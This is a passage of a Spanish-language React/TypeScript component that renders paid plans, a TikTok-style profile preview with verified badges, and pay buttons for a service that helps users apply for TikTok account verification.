    id: "profesional",
    name: "Profesional",
    tagline: "Gestión completa de tu solicitud.",
    price: "5",
    delivery: "72 horas",
    badge: "pill-blue",
    popular: true,
    features: [
      { icon: UserRound, text: "Todo lo incluido en Esencial" },
      { icon: Sparkles, text: "Optimización de bio, foto y enlaces" },
      { icon: ShieldCheck, text: "Preparación y envío de la solicitud" },
      { icon: Clock, text: "Revisión prioritaria" },
      { icon: Headphones, text: "Soporte por chat" },
    ],
  },
  {
    id: "elite",
    name: "Élite",
    tagline: "Acompañamiento personal de principio a fin.",
    price: "15",
    delivery: "24 horas",
    badge: "pill-gold",
    features: [
      { icon: UserRound, text: "Todo lo incluido en Profesional" },
      { icon: LineChart, text: "Plan de crecimiento y autoridad" },
      { icon: Sparkles, text: "Gestor personal dedicado" },
      { icon: ShieldCheck, text: "Reenvío ilimitado de solicitudes" },
      { icon: Headphones, text: "Soporte prioritario 24/7" },
    ],
  },
];

function CheckDot({ tone }: { tone: "blue" | "gold" }) {
  return (
    <span
      className={`flex h-[18px] w-[18px] shrink-0 items-center justify-center rounded-full ${
        tone === "gold" ? "bg-verified-gold" : "bg-verified"
      }`}
    >
      <Check className="h-2.5 w-2.5 text-background" strokeWidth={4} />
    </span>
  );
}

/** Vista previa de perfil inspirada en TikTok, con el estilo de insignia de cada plan. */
function ProfilePreview({ username, badge }: { username: string; badge: BadgeStyle }) {
  return (
    <div className="flex flex-col items-center rounded-2xl bg-secondary px-4 py-5">
      <div className="flex h-14 w-14 items-center justify-center rounded-full bg-foreground text-[20px] font-semibold uppercase text-background">
        {username.charAt(0)}
      </div>
      <div className="mt-2 flex max-w-full items-center gap-1.5">
        <span className="truncate text-[15px] font-semibold">@{username}</span>
        {badge === "inline" && <CheckDot tone="blue" />}
      </div>
      {badge !== "inline" && (
        <span className="mt-2 inline-flex items-center gap-1.5 rounded-full bg-card py-1 pl-1 pr-3 text-[12px] font-medium text-muted-foreground">
          <CheckDot tone={badge === "pill-gold" ? "gold" : "blue"} /> Cuenta verificada
        </span>
      )}
      <div className="mt-3 grid w-full grid-cols-3 divide-x divide-border text-center">
        {[
          ["—", "Siguiendo"],
          ["—", "Seguidores"],
          ["—", "Me gusta"],
        ].map(([v, l]) => (
          <div key={l}>
            <p className="text-[14px] font-semibold">{v}</p>
            <p className="text-[11px] text-muted-foreground">{l}</p>
          </div>
        ))}
      </div>
    </div>
  );
}

export function PricingPlans({
  username,
  onPay,
}: {
  username: string;
  onPay?: (plan: Plan) => void;
}) {
  const [selected, setSelected] = useState<Plan | null>(null);

  return (
    <div>
      <div className="space-y-4">
        {plans.map((p) => (
          <article
            key={p.id}
            className={`relative rounded-[24px] border bg-card p-5 ${
              p.popular ? "border-foreground shadow-[var(--shadow-card)]" : "border-border"
            }`}
          >
            {p.popular && (
              <span className="absolute -top-3 left-5 rounded-full bg-foreground px-3 py-1 text-[11px] font-semibold text-background">
                Más elegido
              </span>
            )}

            <div className="grid grid-cols-[minmax(0,1fr)_auto] items-start gap-3">
              <div className="min-w-0">
                <h3 className="text-[20px] font-semibold tracking-tight">{p.name}</h3>
                <p className="mt-0.5 text-[14px] text-muted-foreground">{p.tagline}</p>
              </div>
              <BadgeCheck
                className={`h-6 w-6 shrink-0 ${
                  p.badge === "pill-gold" ? "text-verified-gold" : "text-verified"
                }`}
                strokeWidth={1.75}
              />
            </div>

            <div className="mt-4">
              <ProfilePreview username={username} badge={p.badge} />
            </div>

            <div className="mt-5 flex items-baseline gap-1.5">
              <span className="text-[34px] font-semibold tracking-[-0.03em]">
                {p.price} USD
              </span>
              <span className="text-[13px] text-muted-foreground">pago único</span>
            </div>
            <p className="mt-1 inline-flex items-center gap-1.5 text-[13px] text-muted-foreground">
              <Clock className="h-3.5 w-3.5" strokeWidth={1.75} /> Entrega en {p.delivery}
            </p>

            <ul className="mt-5 space-y-2.5 border-t border-border pt-5">
              {p.features.map((f) => (
                <li key={f.text} className="flex items-center gap-3 text-[15px]">
                  <span className="flex h-8 w-8 shrink-0 items-center justify-center rounded-[10px] bg-secondary">
                    <f.icon className="h-[15px] w-[15px]" strokeWidth={1.75} />
                  </span>
                  {f.text}
                </li>
              ))}
            </ul>

            <button
              data-plan={p.id}
              onClick={() => {
                onPay?.(p);
                setSelected(p);
              }}
              className={`mt-6 h-[50px] w-full rounded-2xl text-[16px] font-semibold transition active:scale-[0.98] ${
                p.popular
                  ? "bg-tiktok text-primary-foreground"
                  : "bg-foreground text-background"
              }`}
            >
              Pagar {p.price} USD
            </button>
          </article>
        ))}
      </div>

      <p className="mt-6 px-2 text-center text-[12px] leading-relaxed text-muted-foreground">
        Al pagar aceptas los{" "}
        <Link to="/terminos" className="text-foreground underline underline-offset-2">
          Términos y condiciones
        </Link>
        . La verificación final la decide TikTok.
      </p>
      <p className="mt-2 flex items-center justify-center gap-1.5 text-[12px] text-muted-foreground">
        <Lock className="h-3 w-3" strokeWidth={2} /> Pago cifrado y seguro
      </p>

      {selected && (
        <PaymentSheet plan={selected} username={username} onClose={() => setSelected(null)} />
      )}
    </div>
  );
}